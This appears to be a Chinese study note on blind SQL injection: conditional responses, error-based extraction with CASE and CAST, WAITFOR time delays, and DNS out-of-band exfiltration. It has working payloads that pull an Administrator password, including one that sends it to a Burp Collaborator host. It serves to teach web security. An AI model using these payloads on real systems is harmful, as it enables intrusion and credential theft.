---
title: Blind SQL injection
date: 2026-12-01
updated: 2026-12-01
tags:
  - SQL注入
  - 盲注
description: Blind SQL injection
---
应用程序中，开发者拿到数据库返回的结果后并不总是会返回给用户，还可以直接将它们应用到对应的代码逻辑中。这意味着，即便存在 SQL 注入，也不会在响应中出现 SQL 语句的结果（[[SQL injection UNION attacks]] 在这就失效了）。这时候就需要用到盲注技术。

## 条件响应

条件响应：SQL 语句运行成功时得到的响应与失败时得到的不一致。

比如，当 SQL 语句执行成功的时候，页面会出现“Welcome back xxx”，而失败时则没有这个信息。

在该情况下，你可以构造条件表达式去提取信息。假设，有一个名为 `Users` 的表，其中包含 `Username` 和 `Password` 两列，并且有一个名为 `Administrator` 的用户。

你可以构造类似下述内容：

```
xyz' AND SUBSTRING((SELECT Password FROM Users WHERE Username = 'Administrator'), 1, 1) > 'm
```

这在拿 `Administrator` 的密码的第一个字符与某猜测字符进行比较，成立与否看响应便知。

通过查找算法（比如二分），很快就能得到 `Administrator` 的密码的第一个字符。

## 基于错误的 SQL 注入（报错注入）

返不返回结果是开发者自己设定的逻辑，然而大多数数据库 API 在数据库报错的时候，会将数据库给的报错信息打印出来，暴露在日志或者响应内容中。如果开发者不正确处理这种报错的情况，则会将报错信息暴露给用户。

### 条件错误

数据库中有很多的条件表达式，如果将其中一个分支设置成能使得数据库报错的语句，则能根据“是否报错”这一信息来判断条件是否成立。

最典型的就是 `CASE`。比如下面的 `CASE` 表达式，由于 1 不等于 2，则返回字符串 a，这不会导致任何错误：

```
xyz' AND (SELECT CASE WHEN (1=2) THEN 1/0 ELSE 'a' END)='a
```

但如果走到 `THEN` 分支，数据库就会计算 `1/0` ，这会导致除零错误：

```
xyz' AND (SELECT CASE WHEN (1=1) THEN 1/0 ELSE 'a' END)='a
```

如果该错误导致响应发生变化，你就可以据此判断注入的条件是否为真。

根据这个原理，你可以用来提取数据：

```
xyz' AND (SELECT CASE WHEN (Username = 'Administrator' AND SUBSTRING(Password, 1, 1) > 'm') THEN 1/0 ELSE 'a' END FROM Users)='a
```

### 通过详细的 SQL 错误消息提取敏感数据

报错信息本身就能为攻击者提供很多的信息。例如，在向 `id` 参数中注入单引号后，就可能会出现该消息：

```
Unterminated string literal started at position 52 in SQL SELECT * FROM tracking WHERE id = '''. Expected char
```

这暴露了应用程序根据我们的输入构造的完整查询。

更高级的操作是，让 SQL 语句执行后的结果去引发报错从而带出结果信息。比如 `CAST()` 函数，它可以将一种数据类型转换为另一种数据类型，但如果攻击者构造：

```sql
CAST((SELECT example_column FROM example_table) AS int)
```

执行 `CAST` 之前，数据库会优先将 `SELECT example_column FROM example_table` 计算出来（比如是一个字符串类型），随后进行类型转换的时候，发现字符串与整型是不兼容的，因此不能转换，就报错：

```
ERROR: invalid input syntax for type integer: "Example data"
```

报错信息带出了查询的结果。

## 触发时间延迟（延迟注入）

数据库中提供了一些能造成时间延迟的表达，配合条件表达式，就能根据“是否延迟”来判断条件是否成立。

例如，在 Microsoft SQL Server 上，可以使用以下语句测试条件：

```
'; IF (1=2) WAITFOR DELAY '0:0:10'-- 
```

```
'; IF (1=1) WAITFOR DELAY '0:0:10'--
```

第一个输入不会触发延迟，第二个输入会触发 10 秒的延迟。

根据该原理，我们可以利用来泄露信息：

```
'; IF (SELECT COUNT(Username) FROM Users WHERE Username = 'Administrator' AND SUBSTRING(Password, 1, 1) > 'm') = 1 WAITFOR DELAY '0:0:{delay}'--
```

## 带外 (OAST) 技术（带外注入）

数据库中的部分语句，会对外发起访问，如果访问的是攻击者受控的资源，则不仅可以证明 SQL 注入的存在性，还能泄露 SQL 语句执行后的结果。

多种网络协议都可用于此目的，但通常最有效的是 DNS。许多生产网络允许 DNS 查询自由出站，因为 DNS 查询对于生产系统的正常运行至关重要。

例如，在 Microsoft SQL Server 中，可以使用以下输入对指定域名执行 DNS 查询：

```
'; exec master..xp_dirtree '//0efdymgw1o5w9inae8mg4dfrgim9ay.burpcollaborator.net/a'--
```

这会使数据库查询以下域名：

```
0efdymgw1o5w9inae8mg4dfrgim9ay.burpcollaborator.net
```

确认能够触发带外交互后（日志记录），便可以利用带外信道从存在漏洞的应用程序中窃取数据。例如：

```
'; declare @p varchar(1024);set @p=(SELECT password FROM users WHERE username='Administrator');exec('master..xp_dirtree "//'+@p+'.cwcsgt05ikji0n1f2qlzn5118sek29.burpcollaborator.net/a"')--
```

此输入会读取 `Administrator` 用户的密码，并将结果作为 Collaborator 的其中一个子域名，并触发 DNS 查询。通过此查询，你可以在日志中查看捕获到的密码：

```
S3cure.cwcsgt05ikji0n1f2qlzn5118sek29.burpcollaborator.net
```